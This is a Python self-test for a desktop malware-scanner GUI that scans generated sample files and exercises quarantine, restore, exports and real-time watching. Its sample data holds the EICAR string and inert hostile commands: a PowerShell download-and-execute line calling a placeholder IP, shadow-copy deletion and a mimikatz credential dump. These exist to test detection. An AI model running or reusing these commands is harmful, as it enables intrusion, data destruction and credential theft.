"""End-to-end self-test: drives the real window, offscreen, with the real libraries installed on this computer.

    python -m ryzage_gui.selftest

It uses a throw-away data folder (nothing of yours is read or changed), builds sample files, runs a scan,
clicks through every page and dashboard card, trusts / quarantines / restores a file, cycles the themes,
cycles themes and closes the window. Every step prints PASS or FAIL; the exit code is 0 only if all pass.
Run it once on each platform (Windows 11, Ubuntu) before you ship.
"""

import os
import shutil
import sys
import tempfile
import time
import traceback

RESULTS = []
REPORT_NAME = "ryzage-selftest-report.txt"


class Tee:
    """Mirror everything printed into a list, so the same text can be saved as a report file."""

    def __init__(self, stream, sink):
        self.stream, self.sink = stream, sink

    def write(self, text):
        self.sink.append(text)
        return self.stream.write(text)

    def flush(self):
        self.stream.flush()


def step(name, fn):
    start = time.time()
    try:
        detail = fn()
        RESULTS.append((name, True, ""))
        print("PASS  {:<46} {:.2f}s {}".format(name, time.time() - start, detail or ""))
    except Exception as exc:  # noqa: BLE001
        RESULTS.append((name, False, repr(exc)))
        print("FAIL  {:<46} {!r}".format(name, exc))
        traceback.print_exc(limit=4)


def pump(app, seconds=0.05):
    end = time.time() + seconds
    while time.time() < end:
        app.processEvents()
        time.sleep(0.01)


def wait_for(app, condition, timeout=60.0):
    end = time.time() + timeout
    while time.time() < end:
        app.processEvents()
        if condition():
            return True
        time.sleep(0.02)
    return False


def main():
    captured = []
    sys.stdout, sys.stderr = Tee(sys.__stdout__, captured), Tee(sys.__stderr__, captured)
    try:
        code = _run()
    finally:
        sys.stdout, sys.stderr = sys.__stdout__, sys.__stderr__
    import platform
    header = ["Ryzage self-test report", time.strftime("%Y-%m-%d %H:%M:%S"),
              "{} {} | Python {}".format(platform.system(), platform.release(), platform.python_version()), ""]
    try:
        with open(REPORT_NAME, "w", encoding="utf-8") as fh:
            fh.write("\n".join(header) + "".join(captured))
        print("Report saved: {}".format(os.path.abspath(REPORT_NAME)))
    except OSError as exc:
        print("Could not save the report file ({}); copy the text above instead.".format(exc))
    return code


def _run():
    home = tempfile.mkdtemp(prefix="ryzage-selftest-")
    os.environ["RYZAGE_HOME"] = home
    os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
    work = os.path.join(home, "samples")
    os.makedirs(work)

    # ---- libraries -----------------------------------------------------------------------------------
    def libs():
        found = []
        for name in ("PySide6", "pefile", "yara", "watchdog", "requests", "keyring"):
            try:
                __import__(name)
                found.append(name)
            except ImportError:
                found.append(name + " (MISSING)")
        return ", ".join(found)
    step("libraries", libs)

    from PySide6.QtWidgets import QApplication, QMessageBox
    app = QApplication.instance() or QApplication(sys.argv)
    app.setStyle("Fusion")

    from ryzage_gui.core import crashlog, settings as settings_mod
    from ryzage_gui.core.history import HistoryStore
    from ryzage_gui.ui import detail as detail_mod, dialogs, motion
    from ryzage_gui.ui.main_window import MainWindow, PAGE_HISTORY, PAGE_SCAN, PAGE_SETTINGS, PAGE_VAULT, PAGE_WATCH
    import ryzage_gui.ui.main_window as main_window_mod

    crashlog.install()
    boxes = []
    QMessageBox.question = staticmethod(lambda *a, **k: QMessageBox.StandardButton.Yes)
    dialogs.confirm = lambda *a, **k: True          # the real dialog waits for a click
    dialogs.information = lambda parent, title, text: boxes.append(("info", (title, text)))
    dialogs.warning = lambda parent, title, text: boxes.append(("warning", (title, text)))
    QMessageBox.warning = staticmethod(lambda *a, **k: boxes.append(("warning", a[1:3])) or QMessageBox.StandardButton.Ok)
    QMessageBox.information = staticmethod(lambda *a, **k: boxes.append(("info", a[1:3])) or QMessageBox.StandardButton.Ok)
    class FakeTechniqueOverlay:
        def __init__(self, host):
            self.scan_requested = type("SignalStub", (), {"connect": lambda _self, handler: None})()
            self.technique_id = None
        def show_technique(self, technique_id, scans):
            self.technique_id = technique_id
            boxes.append(("technique", technique_id))
        def hide(self):
            pass
        def setStyleSheet(self, _qss):
            pass
    detail_mod.TechniqueDialog = FakeTechniqueOverlay
    main_window_mod.TechniqueDialog = FakeTechniqueOverlay

    # ---- sample files --------------------------------------------------------------------------------
    eicar = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    samples = {
        "eicar.com": eicar.encode(),
        "notes.txt": b"hello world\n" * 50,
        "script.ps1": b"powershell -EncodedCommand AAAA; Invoke-Expression (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')\n" * 3
                      + b"vssadmin delete shadows /all\nyour files have been encrypted\nmimikatz sekurlsa::logonpasswords\n",
        "random.bin": os.urandom(300_000),
    }
    for name, data in samples.items():
        with open(os.path.join(work, name), "wb") as fh:
            fh.write(data)

    settings = settings_mod.load()
    settings.onboarded = True
    store = HistoryStore()
    window = MainWindow(settings, store)
    window.apply_theme()
    window.show()
    pump(app, 0.3)
    step("window shows", lambda: window.isVisible() or (_ for _ in ()).throw(AssertionError("not visible")))

    # ---- navigation + Motion C -----------------------------------------------------------------------
    def navigate():
        for index in (PAGE_WATCH, PAGE_HISTORY, PAGE_VAULT, PAGE_SETTINGS, PAGE_SCAN, PAGE_HISTORY, PAGE_SCAN):
            window._go(index)
            pump(app, 0.15)
        for index in (PAGE_WATCH, PAGE_SCAN, PAGE_WATCH, PAGE_SCAN):     # fast switching must not leave a page offset
            window._go(index)
            pump(app, 0.03)
        pump(app, 0.9)
        page = window.pages.currentWidget()
        assert page.pos().x() == 0 and page.pos().y() == 0, "page left offset at {}".format(page.pos())
        return "page at origin"
    step("page navigation with animations", navigate)

    # ---- scan ----------------------------------------------------------------------------------------
    def scan():
        window._start_scan([work], True, False)
        assert wait_for(app, lambda: window.scan_thread is None, 90), "scan did not finish"
        pump(app, 0.5)
        rows = store.list(limit=50)
        assert len(rows) == len(samples), "expected {} scans, got {}".format(len(samples), len(rows))
        return "{} files, verdicts {}".format(len(rows), sorted({r["verdict"].split(" (")[0] for r in rows}))
    step("scan a folder end to end", scan)

    def dashboard():
        window._start_dashboard_build()
        assert wait_for(app, lambda: window._dash_thread is None, 30), "dashboard build did not finish"
        pump(app, 1.0)
    step("dashboard builds", dashboard)

    # ---- clickable cards -----------------------------------------------------------------------------
    dash = window.scan_page.dashboard

    def cards():
        dash.attention_focus.emit()
        pump(app, 0.2)
        dash.history_requested.emit("HIGH", None)
        pump(app, 0.2)
        assert window.pages.currentIndex() == PAGE_HISTORY
        import datetime
        dash.history_requested.emit(None, datetime.date.today())
        pump(app, 0.2)
        assert window.history_page._day == datetime.date.today()
        window.history_page.apply_filter(None, None)
        dash.trusted_requested.emit()
        pump(app, 0.2)
        assert window.pages.currentIndex() == PAGE_VAULT and window.vault_page.tabs.currentIndex() == 1
        dash.vt_requested.emit()
        assert window.pages.currentIndex() == PAGE_SETTINGS
        dash.technique_requested.emit("T1059.001")
        assert any(b[0] == "technique" for b in boxes)
        window._go(PAGE_SCAN)
    step("dashboard card signals", cards)

    def drilldown():
        window._go(PAGE_HISTORY)
        window.history_page.table.selectRow(0)
        window.history_page._view()
        pump(app, 0.5)
    step("History row opens details", drilldown)

    # ---- actions on a file ---------------------------------------------------------------------------
    def actions():
        rows = store.list("script.ps1", limit=5)
        assert rows, "script.ps1 was not scanned"
        report = store.get(rows[0]["id"])
        sha = report["hashes"]["sha256"]
        del boxes[:]
        window._trust(sha, "script.ps1")
        assert store.is_trusted(sha)
        assert any(k == "info" and "File trusted" in str(v) for k, v in boxes), "no follow-up pop-up after Trust"
        window._untrust(sha)
        assert not store.is_trusted(sha)
        del boxes[:]
        window._quarantine_report(report)
        assert not os.path.exists(os.path.join(work, "script.ps1")), "file was not moved"
        assert any(k == "info" and "Moved to quarantine" in str(v) for k, v in boxes), "no follow-up pop-up after Quarantine"
        qid = store.quarantine_list()[0]["id"]
        window._restore(qid)
        assert os.path.exists(os.path.join(work, "script.ps1")), "file was not restored"
        window._open_folder(os.path.join(work, "script.ps1"))          # launches the file manager; only checks it does not raise
        window.detail.show_report(report)
        pump(app, 0.4)
        for tab in range(window.detail.tabs.count()):
            window.detail.tabs.setCurrentIndex(tab)
            pump(app, 0.1)
    step("trust / untrust / quarantine / restore / detail tabs", actions)

    # ---- hold-first, vault time limit, Recycle Bin, Basic / Pro ----------------------------------------
    def vault_flow():
        import datetime
        from ryzage_gui.core import hold, service as svc, trash
        cfg = window.settings
        cfg.hold_flagged, cfg.alert_threshold = True, 1
        path = os.path.join(work, "held_sample.ps1")
        with open(path, "wb") as fh:
            fh.write(b"powershell -EncodedCommand BBBB; vssadmin delete shadows /all\nmimikatz sekurlsa::logonpasswords\n" * 4)
        got = []
        svc.scan_files([path], on_result=got.append)
        report = got[0]
        store.add(report)
        result = hold.hold(store, cfg, report)
        assert result["status"] == "held", result
        assert not os.path.exists(path), "held file was not moved"
        # the dashboard row for a held file builds and has its three decisions
        window._start_dashboard_build()
        assert wait_for(app, lambda: window._dash_thread is None, 30), "dashboard build did not finish"
        pump(app, 0.5)
        held_rows = [r for r in store.held_list()]
        assert len(held_rows) == 1
        window._held_action("keep", held_rows[0]["id"])                 # settles it: leaves Needs attention
        assert store.held_list() == [] and len(store.quarantine_list()) >= 1
        window._restore(held_rows[0]["id"])
        assert os.path.exists(path), "restore failed"
        # expiry: age the entry past five days, housekeeping must delete it
        window._quarantine_report(report)
        qid = store.quarantine_list()[0]["id"]
        old = (datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=6)).isoformat(timespec="seconds")
        store._db.execute("UPDATE quarantine SET quarantined_at = ? WHERE id = ?", (old, qid))
        window._vault_housekeeping()
        assert store.quarantine_list() == [], "expired file was not deleted"
        # delete: the Recycle Bin call is replaced so the self-test never touches a real bin
        with open(path, "wb") as fh:
            fh.write(b"MZ delete me")
        sent = []
        import hashlib
        rep2 = dict(report, file=path, hashes={"sha256": hashlib.sha256(b"MZ delete me").hexdigest()})
        trash.move_to_bin(store, rep2, send=sent.append, unavailable=lambda p: None)
        assert sent == [path]
        # Basic / Pro views
        for mode in ("pro", "basic", "pro", "basic"):
            window._set_view_mode(mode)                      # what the sidebar switch and its labels call
            assert cfg.view_mode == mode and window.view_switch.isChecked() == (mode == "pro")
            window.detail.show_report(report)
            pump(app, 0.2)
        assert window.detail.tabs.count() >= 1
        cfg.hold_flagged, cfg.alert_threshold = False, 45
        return "held, kept, restored, expired, deleted; basic/pro switched"
    step("hold-first, 5-day expiry, delete, Basic/Pro", vault_flow)

    # ---- exports -------------------------------------------------------------------------------------
    def exports():
        from ryzage_gui.core import exporters
        report = store.get(store.list(limit=1)[0]["id"])
        out = os.path.join(home, "out")
        os.makedirs(out)
        exporters.export_html(report, os.path.join(out, "r.html"))
        exporters.export_json(report, os.path.join(out, "r.json"))
        exporters.export_csv([report], os.path.join(out, "r.csv"))
        exporters.export_navigator_layer(report, os.path.join(out, "layer.json"))
    step("exports", exports)

    # ---- themes, animations, settings ----------------------------------------------------------------
    def themes():
        seen = []
        for _ in range(len(settings_mod.THEMES) + 1):
            window._toggle_theme()
            pump(app, 0.2)
            seen.append(window.settings.theme)
        assert set(seen) == set(settings_mod.THEMES), seen
        return " -> ".join(seen)
    step("theme cycling", themes)

    def motion_on():
        assert motion.ENABLED is True      # animation is always on and not user-configurable
        window._go(PAGE_HISTORY)
        window._go(PAGE_SCAN)
        pump(app, 1.0)
    step("animations always on", motion_on)

    # ---- real-time protection ------------------------------------------------------------------------
    def watch():
        folder = os.path.join(home, "watched")
        os.makedirs(folder)
        window.settings.locations = [{"path": folder, "mode": "realtime", "paused": False}]
        window._apply_monitoring(restart=True)
        before = store.count()
        with open(os.path.join(folder, "dropped.bin"), "wb") as fh:
            fh.write(os.urandom(5000))
        assert wait_for(app, lambda: store.count() > before, 20), "file dropped in a watched folder was not scanned"
        window.monitor.stop_all()
    step("real-time watch picks up a new file", watch)

    # ---- close ---------------------------------------------------------------------------------------
    def closing():
        window.close()
        pump(app, 0.3)
    step("window closes cleanly", closing)

    errors = crashlog.log_path()
    leftovers = os.path.exists(errors) and os.path.getsize(errors) > 0
    step("no unexpected errors were logged", lambda: (not leftovers) or (_ for _ in ()).throw(
        AssertionError("see {}".format(errors))))
    failed = [r for r in RESULTS if not r[1]]
    print("\n{} steps, {} failed.".format(len(RESULTS), len(failed)))
    if failed:
        print("Data kept for inspection in", home)
        return 1
    shutil.rmtree(home, ignore_errors=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
